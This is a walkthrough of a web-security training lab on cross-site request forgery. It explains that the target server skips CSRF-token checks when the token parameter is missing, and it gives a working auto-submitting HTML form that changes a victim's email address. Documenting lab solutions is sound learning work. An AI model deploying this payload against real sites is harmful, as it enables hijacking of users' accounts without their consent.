# Lab: CSRF where token validation depends on token being present

## Lab Description

This lab's email change functionality is vulnerable to CSRF.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You can log in to your own account using the credentials: `wiener:peter`.

---

## Step 1 — Analyze the Email Change Request in Burp Suite

1. Log in to the application using the provided credentials (`wiener:peter`).
2. Change the email address to a test value (e.g., `test@example.com`).
3. Intercept the `POST /my-account/change-email` request in Burp Suite Proxy / Repeater.

The baseline request includes a CSRF token:

POST /my-account/change-email HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Content-Type: application/x-www-form-encoding

email=test%40example.com&csrf=YOUR-CSRF-TOKEN

Vulnerability Analysis:
* If the `csrf` parameter is modified to an invalid token, the server rejects the request with an error ("Invalid CSRF token").
* However, if the `csrf` parameter is completely removed from the request body, the server bypasses token validation and successfully processes the email change request.

![Source code analysis](images/01_source_code_analysis.png) 

---

## Step 2 — Construct and Deliver the CSRF Payload

1. Navigate to the Exploit Server provided by the lab.
2. Place the following CSRF HTML PoC into the Body section:

```
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="test2@example2.com" />
</form>
<script>
    document.forms[0].submit();
</script>
```

3. Click "Store" to save the exploit.
4. Click "Deliver exploit to victim" to execute the attack against the simulated user.

Exploit Mechanics:
* The form target points directly to the vulnerable application's change-email endpoint.
* The csrf parameter is intentionally omitted from the form inputs.
* As soon as the victim loads the malicious page, the embedded JavaScript automatically submits the form.
* The victim's browser includes their valid session cookie automatically, and because no CSRF token is required when missing, the email address is changed successfully.

![CSRF Exploit Success](images/02_csrf_exploit.png)
